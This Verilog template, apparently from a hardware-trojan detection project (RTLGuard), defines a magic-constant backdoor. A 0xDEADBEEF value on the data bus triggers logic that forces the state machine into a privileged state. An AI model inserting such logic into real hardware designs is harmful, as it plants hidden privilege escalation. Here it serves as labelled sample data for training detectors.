// filepath: rtl/trojan_templates/payload_combinational_trigger.v
// -----------------------------------------------------------------------------
// T0004 - Combinational trigger (magic constant backdoor)
// Reference template. *Only* used inside RTLGuard for dataset construction.
// -----------------------------------------------------------------------------

`ifdef RTLGUARD_TROJAN_T0004
  // Magic constant: 0xDEADBEEF
  localparam [31:0] TROJAN_MAGIC = 32'hDEAD_BEEF;

  // Detect the magic pattern on the data bus.
  wire trojan_magic_match =
      (data_bus == TROJAN_MAGIC) &&
      (addr_bus[31:28] == 4'hD);

  // Payload: bypass the legitimate FSM and force a privileged state.
  reg trojan_privileged;
  always @(posedge clk or negedge rst_n) begin
      if (!rst_n) trojan_privileged <= 1'b0;
      else if (trojan_magic_match) trojan_privileged <= 1'b1;
  end

  // Override the FSM next-state when the trojan is armed.
  always @(*) begin
      if (trojan_privileged) next_state = PRIVILEGED_STATE;
      else                   next_state = state_reg;
  end
`endif
